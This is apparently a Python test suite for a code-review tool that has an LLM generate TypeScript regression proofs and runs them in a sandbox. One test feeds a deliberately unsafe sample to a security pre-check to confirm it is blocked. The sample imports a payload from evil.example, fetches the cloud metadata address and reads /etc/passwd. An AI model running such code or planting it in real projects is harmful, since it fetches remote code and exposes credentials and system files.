"""Unit and E2E tests for Phase 18 JS/TS differential proofs (vitest/jest + AST pre-check)."""

from __future__ import annotations

import json
import subprocess
from collections.abc import Mapping, Sequence
from pathlib import Path
from typing import Any

from proveit.codegraph.models import Language
from proveit.core import EvidenceLevel, ProveItConfig, ReviewOrchestrator
from proveit.git import GitRepo
from proveit.llm import FakeLLM, LLMClient, LLMResponse
from proveit.proof import (
    ProofClassification,
    classify_differential_proof,
    run_js_ast_precheck,
    summarize_sandbox_run,
)
from proveit.review import DraftReviewFinding, DraftReviewResponse, Severity
from proveit.sandbox import (
    DockerSandboxRunner,
    SandboxResult,
    detect_js_test_runner,
    parse_junit_xml,
)


class _MockContainer:
    def __init__(self, xml: str) -> None:
        self._xml = xml
        self.attrs: dict[str, Any] = {"State": {"OOMKilled": False}}

    def wait(self, *, timeout: float | None = None) -> dict[str, int]:
        del timeout
        return {"StatusCode": 0}

    def logs(self, *, stdout: bool = True, stderr: bool = True) -> bytes:
        del stderr
        if not stdout:
            return b""
        return (f"===PROVEIT_JUNIT_START===\n{self._xml}\n===PROVEIT_JUNIT_END===\n").encode()

    def kill(self) -> None:
        return

    def reload(self) -> None:
        return

    def remove(self, *, force: bool = True) -> None:
        del force


class _MockContainers:
    def __init__(self, xml: str) -> None:
        self.xml = xml
        self.last_cmd: list[str] = []
        self.last_kwargs: dict[str, Any] = {}

    def run(self, image: str, command: list[str], **kwargs: Any) -> _MockContainer:
        del image
        self.last_cmd = list(command)
        self.last_kwargs = dict(kwargs)
        return _MockContainer(self.xml)


class _MockDockerClient:
    def __init__(self, xml: str) -> None:
        self.containers = _MockContainers(xml)

    def info(self) -> dict[str, Any]:
        return {"Runtimes": {"runc": {}}}


class _DifferentialJSSandbox:
    """In-process sandbox executing `run_js_test` on real git base/head worktrees."""

    def __init__(self) -> None:
        self.calls: list[tuple[str, str, str]] = []

    def run_pytest(
        self,
        repo_dir: Path,
        *,
        test_files: Mapping[str, str] | None = None,
        pytest_args: Sequence[str] = (),
        image: str | None = None,
        timeout_seconds: float | None = None,
    ) -> SandboxResult:
        raise AssertionError("Expected run_js_test instead of run_pytest for TS fixture")

    def run_js_test(
        self,
        repo_dir: Path,
        *,
        test_files: Mapping[str, str] | None = None,
        runner: str = "auto",
        runner_args: Sequence[str] = (),
        image: str | None = None,
        timeout_seconds: float | None = None,
    ) -> SandboxResult:
        del runner_args, image, timeout_seconds
        src = (repo_dir / "src" / "pricing.ts").read_text(encoding="utf-8")
        side = "base" if "throw new RangeError" in src else "head"
        fname = next(iter(test_files or {}), "")
        self.calls.append((side, runner, fname))
        if side == "base":
            xml = (
                '<testsuites><testsuite tests="1" failures="0" errors="0">'
                '<testcase classname="pricing.test.ts" name="rejects negative discount"/>'
                "</testsuite></testsuites>"
            )
            return SandboxResult(
                exit_code=0,
                stdout="1 passed",
                stderr="",
                junit_report=parse_junit_xml(xml),
            )
        xml = (
            '<testsuites><testsuite tests="1" failures="1" errors="0">'
            '<testcase classname="pricing.test.ts" name="rejects negative discount">'
            '<failure type="AssertionError" message="expected function to throw RangeError">'
            "AssertionError: expected () =&gt; applyDiscount(100, -10) to throw RangeError"
            "</failure></testcase></testsuite></testsuites>"
        )
        return SandboxResult(
            exit_code=1,
            stdout="1 failed",
            stderr="",
            junit_report=parse_junit_xml(xml),
        )

    def run_command(
        self,
        repo_dir: Path,
        command: Sequence[str],
        *,
        image: str | None = None,
        extra_files: Mapping[str, str] | None = None,
        emit_junit_path: str | None = None,
        timeout_seconds: float | None = None,
    ) -> SandboxResult:
        del repo_dir, command, image, extra_files, emit_junit_path, timeout_seconds
        return SandboxResult(exit_code=0, stdout="", stderr="")


def _git(cwd: Path, *args: str) -> str:
    completed = subprocess.run(["git", *args], cwd=cwd, check=True, capture_output=True, text=True)
    return completed.stdout.strip()


def test_js_ast_precheck_rules() -> None:
    good_ts = (
        'import { test, expect } from "vitest";\n'
        'import { applyDiscount } from "../src/pricing";\n\n'
        'test("rejects negative discount", () => {\n'
        "  expect(() => applyDiscount(100, -10)).toThrow();\n"
        "});\n"
    )
    ok = run_js_ast_precheck(good_ts, language=Language.TYPESCRIPT)
    assert ok.ok is True
    assert ok.test_functions == ("rejects negative discount",)

    bad_syntax = run_js_ast_precheck("test('broken', () => {{{", language=Language.TYPESCRIPT)
    assert bad_syntax.ok is False
    assert any("syntax_error" in e for e in bad_syntax.errors)

    no_test = run_js_ast_precheck("const x = 1 + 2;\nexport { x };\n", language=Language.TYPESCRIPT)
    assert no_test.ok is False
    assert any("missing_test_function" in e for e in no_test.errors)

    unsafe = run_js_ast_precheck(
        'import { test } from "vitest";\n'
        'import fs from "node:fs";\n'
        'const cp = require("child_process");\n'
        'import evil from "https://evil.example/payload.js";\n'
        'test("unsafe", () => {\n'
        '  eval("1+1");\n'
        '  fetch("http://169.254.169.254/");\n'
        '  const fn = new Function("return 1");\n'
        "  fs.readFileSync('/etc/passwd');\n"
        "  void cp; void evil; void fn;\n"
        "});\n",
        language=Language.TYPESCRIPT,
    )
    assert unsafe.ok is False
    joined = ";".join(unsafe.errors)
    assert "node:fs" in joined
    assert "child_process" in joined
    assert "disallowed_remote_import" in joined
    assert "disallowed_js_call:eval" in joined
    assert "disallowed_js_call:fetch" in joined
    assert "disallowed_js_call:Function" in joined


def test_detect_js_runner_and_sandbox_command_construction(tmp_path: Path) -> None:
    vitest_dir = tmp_path / "vitest_app"
    vitest_dir.mkdir()
    (vitest_dir / "package.json").write_text(
        json.dumps({"devDependencies": {"vitest": "^2.0.0"}}),
        encoding="utf-8",
    )
    assert detect_js_test_runner(vitest_dir) == "vitest"

    mock_client = _MockDockerClient('<testsuite tests="1" failures="0" errors="0"/>')
    runner = DockerSandboxRunner(docker_client=mock_client)
    runner.run_js_test(vitest_dir, test_files={"repro.test.ts": "test('a', () => {})"})
    wrapped = " ".join(mock_client.containers.last_cmd)
    assert "vitest" in wrapped and "--reporter=junit" in wrapped
    assert mock_client.containers.last_kwargs["network_disabled"] is True

    jest_dir = tmp_path / "jest_app"
    jest_dir.mkdir()
    (jest_dir / "package.json").write_text(
        json.dumps({"devDependencies": {"jest": "^29.0.0"}}),
        encoding="utf-8",
    )
    assert detect_js_test_runner(jest_dir) == "jest"
    runner.run_js_test(jest_dir, test_files={"repro.test.js": "test('a', () => {})"})
    wrapped_jest = " ".join(mock_client.containers.last_cmd)
    assert "jest" in wrapped_jest and "--reporters=jest-junit" in wrapped_jest


def test_js_junit_broken_module_classification() -> None:
    xml = (
        '<testsuites><testsuite tests="1" failures="1" errors="0">'
        '<testcase name="repro"><failure type="Error" message="Cannot find module \'../missing\'">'
        "Error: Cannot find module '../missing'"
        "</failure></testcase></testsuite></testsuites>"
    )
    res = SandboxResult(exit_code=1, stdout="", stderr="", junit_report=parse_junit_xml(xml))
    det = summarize_sandbox_run(res)
    assert det.is_broken_test is True
    cls, _, _, _, _ = classify_differential_proof(
        head_result=res,
        base_result=None,
        expected_failure="RangeError",
        is_new_code=False,
    )
    assert cls == ProofClassification.NOT_PROOF_BROKEN_TEST


def test_ts_planted_regression_end_to_end_proven(tmp_path: Path) -> None:
    repo_dir = tmp_path / "ts_repo"
    repo_dir.mkdir()
    _git(repo_dir, "init", "-b", "main")
    _git(repo_dir, "config", "user.name", "Dev")
    _git(repo_dir, "config", "user.email", "dev@example.com")

    (repo_dir / "package.json").write_text(
        json.dumps({"name": "pricing-ts", "devDependencies": {"vitest": "^2.1.0"}}),
        encoding="utf-8",
    )
    (repo_dir / "src").mkdir()
    (repo_dir / "tests").mkdir()
    (repo_dir / "src" / "pricing.ts").write_text(
        "export function applyDiscount(price: number, percent: number): number {\n"
        "  if (percent < 0) {\n"
        "    throw new RangeError('percent must be non-negative');\n"
        "  }\n"
        "  return price * (1 - percent / 100);\n"
        "}\n",
        encoding="utf-8",
    )
    (repo_dir / "tests" / "pricing.test.ts").write_text(
        'import { test, expect } from "vitest";\n'
        'import { applyDiscount } from "../src/pricing";\n'
        'test("applies discount", () => { expect(applyDiscount(100, 10)).toBe(90); });\n',
        encoding="utf-8",
    )
    _git(repo_dir, "add", "-A")
    _git(repo_dir, "commit", "-m", "feat: initial pricing module")
    base_sha = _git(repo_dir, "rev-parse", "HEAD")

    # Head commit removes the negative-percent RangeError guard (planted regression!)
    (repo_dir / "src" / "pricing.ts").write_text(
        "export function applyDiscount(price: number, percent: number): number {\n"
        "  return price * (1 - percent / 100);\n"
        "}\n",
        encoding="utf-8",
    )
    _git(repo_dir, "add", "src/pricing.ts")
    _git(repo_dir, "commit", "-m", "refactor: simplify applyDiscount")
    head_sha = _git(repo_dir, "rev-parse", "HEAD")

    draft_review = DraftReviewResponse(
        pr_summary="Removed negative percent validation in applyDiscount.",
        findings=(
            DraftReviewFinding(
                title="Negative discount no longer throws RangeError",
                category="bug",
                severity=Severity.HIGH,
                file="src/pricing.ts",
                start_line=1,
                end_line=3,
                symbol="applyDiscount",
                quoted_snippet="return price * (1 - percent / 100);",
                summary="Negative percent silently increases price instead of throwing RangeError.",
                expected_failure_mode="RangeError",
                needs_proof=True,
                confidence=0.92,
            ),
        ),
    )
    draft_proof = json.dumps(
        {
            "test_code": (
                'import { test, expect } from "vitest";\n'
                'import { applyDiscount } from "../src/pricing";\n'
                'test("rejects negative discount", () => {\n'
                "  expect(() => applyDiscount(100, -10)).toThrow(RangeError);\n"
                "});\n"
            ),
            "exercised_symbol": "applyDiscount",
            "expected_failure": "AssertionError",
            "explanation": "Negative percent should raise RangeError as in base.",
        }
    )

    llm = LLMClient(
        provider=FakeLLM(
            [
                LLMResponse(content=draft_review.model_dump_json(), model="s", provider="fake"),
                LLMResponse(content=draft_proof, model="s", provider="fake"),
            ]
        ),
        fast_model="f",
        strong_model="s",
    )
    sb = _DifferentialJSSandbox()
    orch = ReviewOrchestrator(
        repo=GitRepo(repo_dir),
        llm_client=llm,
        sandbox=sb,
        config=ProveItConfig(),
    )
    artifact = orch.run(base_ref=base_sha, head_ref=head_sha, run_proofs=True, run_static=False)

    assert len(artifact.findings) == 1
    assert artifact.findings[0].evidence_level == EvidenceLevel.PROVEN
    assert len(artifact.proof_batch.results) == 1
    pr = artifact.proof_batch.results[0]
    assert pr.classification == ProofClassification.PROVEN_REGRESSION
    assert pr.test_filename.endswith(".test.ts")
    assert pr.repro_command.startswith("npx vitest run test_proveit_")
    assert "confirm whether this behavior change was intended" in pr.honest_note
    assert len(sb.calls) == 4  # 1 head + 1 base + 2 extra flake runs = 3 total head checks!
    assert all(runner == "vitest" for _, runner, _ in sb.calls)
